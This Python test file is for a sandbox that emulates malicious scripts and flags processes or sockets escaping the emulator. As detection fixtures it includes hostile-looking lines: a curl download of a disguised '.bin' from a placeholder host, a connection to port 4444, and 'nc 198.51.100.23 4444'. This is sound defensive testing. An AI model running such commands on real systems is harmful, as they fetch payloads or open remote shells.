"""The run watches itself: a process of the run's tree that is not one of the runner's tools, or a network socket
held by any of them, is reported as a possible escape attempt (highlight + warning). /proc is read, nothing else:
a made-up /proc here, and a real stand-in tool that starts a process and opens a socket."""
from __future__ import annotations

import base64
import json
import os
import sys
import textwrap
import time
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_runs import Wsl
from test_dynamic_scripts import env  # noqa: F401 - the fixture

from docutracex.dynamic import runs, trace

pytestmark = pytest.mark.skipif(sys.platform != "linux", reason="/proc")


def _watch_ns() -> dict:
    src = runs.INSIDE.read_text()
    block = src[src.index("import re as _wre"):src.index("def _on_stop(_sig, _frm):")]
    g: dict = {"T0": time.time(), "time": time}
    exec(compile(block, "inside-watch", "exec"), g)  # noqa: S102
    return g


def _proc(root: Path, pid: int, comm: str, ppid: int, cmd: str = "", sockets: tuple = ()) -> None:
    d = root / str(pid)
    (d / "fd").mkdir(parents=True)
    (d / "net").mkdir()
    (d / "stat").write_text(f"{pid} ({comm}) S {ppid} 1 1 0 -1\n")
    (d / "cmdline").write_bytes(cmd.replace(" ", "\0").encode() + b"\0")
    for i, ino in enumerate(sockets):
        os.symlink(f"socket:[{ino}]", d / "fd" / str(10 + i))
    os.symlink("pipe:[1]", d / "fd" / "1")
    hdr = "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n"
    # 192.0.2.10:49152 → 198.51.100.23:4444, SYN-SENT, inode 555 (only pid 7 holds it)
    row = "   0: 0A0200C0:C000 176433C6:115C 02 00000000:00000000 00:00000000 00000000  1001        0 555 1\n"
    (d / "net" / "tcp").write_text(hdr + row)
    (d / "net" / "udp").write_text(hdr)


def test_unexpected_processes_and_sockets(tmp_path) -> None:
    g = _watch_ns()
    root = tmp_path / "proc"
    _proc(root, 1, "unshare", 0)
    _proc(root, 3, "setpriv", 1)
    _proc(root, 5, "python3", 3, "python3 -c boot")                    # the runner
    _proc(root, 7, "node", 5, "node run.js sample.js", sockets=("555", "777"))   # its tool: expected
    _proc(root, 9, "sh", 7, "sh -c curl http://cdn-update.example.net/factura-2026-0187.bin")
    _proc(root, 12, "curl", 9, "curl http://cdn-update.example.net/factura-2026-0187.bin")
    _proc(root, 30, "sleep", 1, "sleep 600")                           # daemonised: re-parented to pid 1
    seen = {"p": set(), "s": set()}
    procs, socks = g["watch_once"](str(root), 5, seen)
    assert [(p["comm"], p["parent"]) for p in procs] == [("sh", "node"), ("curl", "sh"), ("sleep", "unshare")]
    assert procs[1]["cmdline"].endswith("factura-2026-0187.bin")
    assert socks == [{"proto": "tcp", "local": "192.0.2.10:49152", "remote": "198.51.100.23:4444", "state": "syn-sent",
                      "pid": 7, "comm": "node", "t": socks[0]["t"]}]
    assert g["watch_once"](str(root), 5, seen) == ([], [])             # reported once
    # far from its namespace's root (a test, or no PID namespace): only the runner's own descendants
    procs, _ = g["watch_once"](str(root), 500, {"p": set(), "s": set()})
    assert procs == []


def test_the_trace_highlights_it() -> None:
    watch = {"processes": [{"pid": 12, "ppid": 9, "comm": "curl", "cmdline": "curl http://198.51.100.23/x",
                            "parent": "sh", "t": 1.5}],
             "sockets": [{"proto": "tcp", "local": "192.0.2.10:49152", "remote": "198.51.100.23:4444",
                          "state": "syn-sent", "pid": 7, "comm": "node", "t": 2.0}]}
    t = trace.build({"tool": "winmock", "report": [], "watch": watch}, Path("/nonexistent"))
    texts = [h["text"] for h in t["highlights"] if h["cat"] == "escape"]
    assert len(texts) == 2 and all(x.startswith(trace.ESCAPE) for x in texts)
    assert "process curl (pid 12, started by sh" in texts[0] and "198.51.100.23:4444 syn-sent held by node" in texts[1]
    assert t["watch"] == watch


BOXJS_ESCAPE = textwrap.dedent('''
    import os, socket, subprocess, sys, time
    out = [a.split("=", 1)[1] for a in sys.argv if a.startswith("--output-dir=")][0]
    os.makedirs(os.path.join(out, os.path.basename(sys.argv[1]) + ".results"))
    open(os.path.join(out, os.path.basename(sys.argv[1]) + ".results", "IOC.json"), "w").write("[]")
    p = subprocess.Popen(["sleep", "3"])                       # a process the runner never starts
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)        # and a network socket
    s.bind(("127.0.0.1", 0))
    time.sleep(1.6)
    p.kill()
''')


def test_a_run_reports_what_escaped_the_tools(env, tmp_path, monkeypatch) -> None:  # noqa: F811
    (tmp_path / "boxjs_escape.py").write_text(BOXJS_ESCAPE)
    monkeypatch.setitem(runs.XTOOLS, "boxjs", str(tmp_path / "boxjs_escape.py"))
    w = Wsl()
    r = runs.execute(b"// factura 2026-0187\r\nWScript.Echo(1);", "factura.js", run=w.run, popen=w.popen(env / "stub"),
                     exe="wsl.exe")
    assert r["state"] == "done", (r["error"], r["stderr"][-1500:])
    watch = r["result"].get("watch") or {}
    assert any(p["comm"] == "sleep" and p["cmdline"] == "sleep 3" for p in watch.get("processes", [])), watch
    assert any(s["proto"] == "udp" and s["local"].startswith("127.0.0.1:") for s in watch.get("sockets", [])), watch
    assert r["warnings"][0].startswith("Possible escape attempt / activity outside the emulator")
    t = trace.build(r["result"], env / "t", base64.b64decode(r["result"].get("dropped_zip_b64") or ""))
    assert sum(h["cat"] == "escape" for h in t["highlights"]) >= 2
    assert json.dumps(t["watch"])


def test_an_ordinary_run_reports_nothing(env) -> None:  # noqa: F811
    w = Wsl()
    r = runs.execute(b"// factura 2026-0187\r\nvar sh = new ActiveXObject('WScript.Shell');", "factura.js", run=w.run,
                     popen=w.popen(env / "stub"), exe="wsl.exe")
    assert r["state"] == "done" and "watch" not in r["result"], r["result"].get("watch")


def test_the_escape_sample(env, monkeypatch) -> None:  # noqa: F811
    import zipfile
    m = env / "images" / "dtx-sandbox-1.json"
    info = json.loads(m.read_text())
    info["tools"]["winmock"] = "2.8"
    m.write_text(json.dumps(info))
    monkeypatch.setitem(runs.PYTHON, "py", sys.executable)
    with zipfile.ZipFile(Path(__file__).resolve().parent.parent / "samples" / "samples.zip") as z:
        data = z.read("python/sample_py_escape_attempt.py", pwd=b"infected")
    w = Wsl()
    r = runs.execute(data, "factura.py", run=w.run, popen=w.popen(env / "stub"), exe="wsl.exe")
    assert r["state"] == "done", (r["error"], r["stderr"][-1500:])
    watch = r["result"].get("watch") or {}
    assert [p["cmdline"] for p in watch.get("processes", [])] == ["sleep 2"], watch
    assert [(s["proto"], s["local"].split(":")[0]) for s in watch.get("sockets", [])] == [("udp", "0.0.0.0")], watch
    t = trace.build(r["result"], env / "t", base64.b64decode(r["result"].get("dropped_zip_b64") or ""))
    assert any(n["url"].endswith("factura-2026-0187.pdf") for n in t["network"])
    assert sum(h["cat"] == "escape" for h in t["highlights"]) == 2


def test_box_js_talking_to_itself_is_not_an_escape() -> None:
    """box-js's sync-rpc helper (a second node on 127.0.0.1) is noted in the log, not flagged."""
    own = [{"proto": "tcp", "local": "127.0.0.1:46803", "remote": "0.0.0.0:0", "state": "listen", "pid": 38,
            "comm": "node", "t": 2.5},
           {"proto": "tcp", "local": "127.0.0.1:51000", "remote": "127.0.0.1:46803", "state": "established",
            "pid": 37, "comm": "node", "t": 2.6}]
    other = [{"proto": "udp", "local": "127.0.0.1:5000", "remote": "0.0.0.0:0", "state": "", "pid": 40,
              "comm": "python3", "t": 3.0},
             {"proto": "tcp", "local": "0.0.0.0:4444", "remote": "0.0.0.0:0", "state": "listen", "pid": 41,
              "comm": "node", "t": 3.1}]
    t = trace.build({"tool": "box-js", "report": [], "watch": {"sockets": own}}, Path("/nonexistent"))
    assert not [h for h in t["highlights"] if h["cat"] == "escape"] and "watch" not in t
    assert sum("runner's own tcp socket on loopback" in ln for ln in t["log"]) == 2
    t = trace.build({"tool": "box-js", "report": [], "watch": {"sockets": own + other}}, Path("/nonexistent"))
    assert len([h for h in t["highlights"] if h["cat"] == "escape"]) == 2 and t["watch"]["sockets"] == other


def test_box_js_ping_with_nc_is_not_an_escape() -> None:
    """sync-rpc pings its helper with ``nc 127.0.0.1 <port>`` (started by node): a log note."""
    watch = {"processes": [{"pid": 68, "ppid": 37, "comm": "nc", "cmdline": "nc 127.0.0.1 46725", "parent": "node",
                            "t": 3.6}],
             "sockets": [{"proto": "tcp", "local": "127.0.0.1:52766", "remote": "127.0.0.1:46725",
                          "state": "established", "pid": 68, "comm": "nc", "t": 3.6}]}
    t = trace.build({"tool": "box-js", "report": [], "watch": watch}, Path("/nonexistent"))
    assert not [h for h in t["highlights"] if h["cat"] == "escape"] and "watch" not in t
    assert any("nc 127.0.0.1 46725" in ln for ln in t["log"])
    watch["processes"][0]["cmdline"] = "nc 198.51.100.23 4444"        # anywhere else: still flagged
    t = trace.build({"tool": "box-js", "report": [], "watch": watch}, Path("/nonexistent"))
    assert any(h["cat"] == "escape" and "nc 198.51.100.23" in h["text"] for h in t["highlights"])


def test_an_evaluator_error_is_a_highlight() -> None:
    t = trace.build({"tool": "evaluator", "report": [{"api": "wsf.evaluator.error", "args": ["esprima is not installed"],
                                                     "cat": "other"}]}, Path("/nonexistent"))
    assert any(h["cat"] == "emulator" and "esprima is not installed" in h["text"] for h in t["highlights"])
